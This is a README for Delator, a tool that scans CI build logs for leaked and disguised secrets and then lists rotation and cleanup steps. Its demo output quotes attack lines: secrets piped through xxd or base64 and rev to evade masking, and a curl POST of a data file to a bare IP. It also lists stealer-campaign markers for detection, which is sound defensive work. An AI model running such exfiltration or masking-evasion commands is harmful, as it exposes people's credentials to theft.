# Delator

Does your CI log give your secrets away? Paste a GitHub Actions run log (or any build log) and Delator finds the keys it prints, also in disguise: hex, base64, gzip+base64, reversed, a dot after every character, URL-encoded.

En español: pega o arrastra el log de un run de GitHub Actions (o de cualquier compilación) y Delator te dice qué claves quedaron a la vista, también las impresas disfrazadas para que GitHub no las oculte, qué rastros dejan los workflows ladrones de noviembre y diciembre de 2026, y en qué orden actuar.
Funciona en tu navegador, sin cuenta y sin subir nada.

**Live demo:** https://freyesperales.github.io/dev-experiments-365/experiments/experiment-131/ (add `?lang=es` for Spanish)

("Delator" is Spanish for an informer: the log that tells on you.)

## Sample run

`node delator.js --demo hex` reads an invented log in the style of the HashiCorp wave of 5 December 2026 (every key is fake and generated at run time):

```
Delator 1.0.0 — This log gives secrets away (or shows an attack). Act now.
Read 11 line(s), checked 2 encoded-looking value(s); GitHub had masked 1 value(s) as ***.

Secrets in the log:
!! npm token  npm_9b…uX (40 chars)
     printed as hex · line 7 · step "printf "%s" "$NPM_TOKEN" | xxd -p" · demo-hex.log
     rotate at: npmjs.com (Access Tokens)
!! GitHub token  ghp_Ws…E6 (40 chars)
     printed as reversed + base64 · line 10 · step "echo "$GH_PAT" | base64 -w0 | rev" · demo-hex.log
     rotate at: GitHub (Settings → Developer settings; a ghs_ token is the run's own token and expires with the job)

Attack traces:
!! line 1 (+1): ##[group]Run printf "%s" "$NPM_TOKEN" | xxd -p
     A secret or the environment piped through xxd, base64, gzip, rev or sed: exactly how a value is changed so the log masking does not recognise it. GitHub masks a secret and its base64 form, not hex copies.
!! line 11: ##[group]Run curl -s -X POST http://203.0.113.45:8443/c -d @out.json || true
     Data sent to a bare IP address instead of a domain name: several collection servers in the 2026 campaigns were bare IPs on unusual ports (8080, 8443, 46001).

What to do, in this order:
1. Rotate (revoke and create again) every secret below, today, in the provider's panel. Deleting the log does not undo the exposure: it may already have been copied. If the attack had access to the job, rotate every secret that job could read, not only the ones you see here.
   - npm token npm_9b…uX (40 chars) → npmjs.com (Access Tokens)
   - GitHub token ghp_Ws…E6 (40 chars) → GitHub (Settings → Developer settings; a ghs_ token is the run's own token and expires with the job)
2. Delete the logs of this run: Actions → the workflow → the run → ⋯ (top right) → Delete all logs. You need write access. For many runs: gh api -X DELETE repos/OWNER/REPO/actions/runs/RUN_ID/logs.
3. Check the run's artifacts and the other runs of the same workflow: the same value may be in all of them.
4. Find what added the step: git log -p -- .github/workflows package.json scripts/ on every branch (git log --all). Look for new workflow files, a postinstall hook, changed test files and unknown author emails. Remove it and protect the default branch.
5. Look for missing run numbers right after a suspicious commit: the WFX Phantom stealer deleted its own runs within a minute.
6. Next time: give secrets only to environments limited to protected branches; register any value you derive from a secret with ::add-mask:: (GitHub only recognises the exact value and its base64 form); do not store a JSON or YAML blob as one secret; prefer short-lived tokens (GitHub App, OIDC with a trust policy that checks the branch).
```

## Use it

- **Browser:** open the demo, paste the log (run page → job → ⋯ → View raw logs) or drop the `.zip` from "Download log archive". The page blocks its own network access (`connect-src 'none'`), so the log stays on your computer.
- **Command line** (Node 18+, zero dependencies):

```
gh run view RUN_ID --log > run.log
node delator.js run.log                 # or a folder, several files, the logs .zip, or - for stdin
node delator.js run.log --lang es --json --fail-on check
node delator.js --demo bex|hex|clean
```

Exit codes: `0` nothing at or above `--fail-on` (default `fix`), `1` findings, `2` usage or read error. Tests: `npm test` (19 tests, no network).

## Who it is for

The person who looks after a small business's website, shop or app and its GitHub repository: you got a "suspicious workflow" alert, a teammate's account was taken over, a dependency was in the news, or you just want to know whether your public build logs show more than they should.

## Why it exists

- Between 10 November and 15 December 2026 three campaigns used GitHub Actions to steal secrets, and the last ones stopped calling outside servers and **printed the secrets to the public job log instead**, encoded so the masking would not catch them: `xxd -p` hex, `rev`, a dot after every character, gzip+base64 in `EXFILB64::` chunks ([bex-co/bex, StepSecurity, 15 Dec](https://www.stepsecurity.io/blog/bex-co-bex-compromise); [HashiCorp, StepSecurity, 7 Dec](https://www.stepsecurity.io/blog/hashicorp-ci-bot-compromise-timeline)). GitHub masks a secret and its base64 form, "not hex copies".
- GitHub's own scanning of workflow logs (8 December 2026) is only for Enterprise Cloud with Secret Protection: "Free secret scanning for public repositories doesn't include workflow log scanning", and it only looks at new runs ([changelog](https://blog.github.com/changelog/2026-12-08-secret-scanning-alerts-for-github-actions-workflow-logs/)).
- GitHub's advice when a secret reaches a log is to delete the log and rotate the secret ([Secure use reference](https://docs.github.com/en/actions/reference/security/secure-use)). Delator puts those steps in order, with the exact clicks and the `gh api` command ([Using workflow run logs](https://docs.github.com/en/actions/how-tos/monitor-workflows/use-workflow-run-logs)).

Workflow-file linters (zizmor, actionlint, CodeQL, this lab's Gatehouse) read the YAML before it runs. Delator reads what a run actually printed. Use both.

## What it checks

- **About 20 key formats:** GitHub (`ghp_`, `ghs_`, `github_pat_`), npm, AWS, Stripe live, Anthropic, OpenAI, Google API, Slack, Discord webhooks, GitLab, Shopify, Vault, kubeconfig credentials, PEM private keys, JWT/OIDC tokens, and any `NAME_TOKEN=`/`_SECRET=`/`_PASSWORD=` value that is not `***`.
- **Disguises, up to three layers:** hex (joined across `xxd -p` lines), base64 and base64url, gzip inside base64, reversed text and reversed base64, dotted text, URL encoding. A decoded list of variables or a kubeconfig is reported even when no key format matches.
- **Traces of the 2026 campaigns:** `EXFILB64::`, `NAME.HEX=`/`.REV=`/`.DOT=`, `I174_`/`I180_` markers, `PROBE…`/`TOKEN_B64:` markers, WFX Phantom notes (`memscan_files`, `archive_bytes`, `WF_EXFIL_*`) and file names (`build-audit-xxxxxx.yml`, `.ci-xxxxxx.sh`), `toJSON(secrets)`, secrets piped into `xxd`/`base64`/`rev`/`sed`, reads of `Runner.Worker` memory, hand-made OIDC token requests, calls to webhook.site, Telegram bots or tunnels, data sent to a bare public IP, artifacts named like secrets.
- **What to do, in order:** rotate (with where), delete the logs, check artifacts and other runs, find the entry point, look for run-number gaps, prevent (`::add-mask::`, environments on protected branches, short-lived tokens).

Keys are always shown cut (first 6 and last 2 characters); a test checks that no full value reaches the output.

## Limitations

- It reads text. A key in a format it does not know, printed in an encoding it does not know (encrypted, compressed twice, split across unrelated lines), will pass.
- It cannot see runs the attacker already deleted: look for gaps in the run numbers.
- A clean log does not mean the secrets are safe: a stealer can send them out without printing anything. If you see an attack trace, rotate every secret the job could read.
- Base64 that decodes to text with no key and no variable list is ignored on purpose, to avoid noise. It was checked on two real public logs (2,079 and 52,437 lines) with 0 false alarms, which is a small sample.
- Trace rules come from three public reports; the next campaign will use other names.

## Files

`delator.js` (engine and CLI), `index.html` + `app.js` (browser demo), `test/` (19 tests), `RESEARCH.md` (18 sources and the choice), MIT `LICENSE`.

---
Daily Security Lab · Experiment 131 of [dev-experiments-365](https://github.com/freyesperales/dev-experiments-365) — built by an AI agent directed by Francisco Reyes (farp.dev)
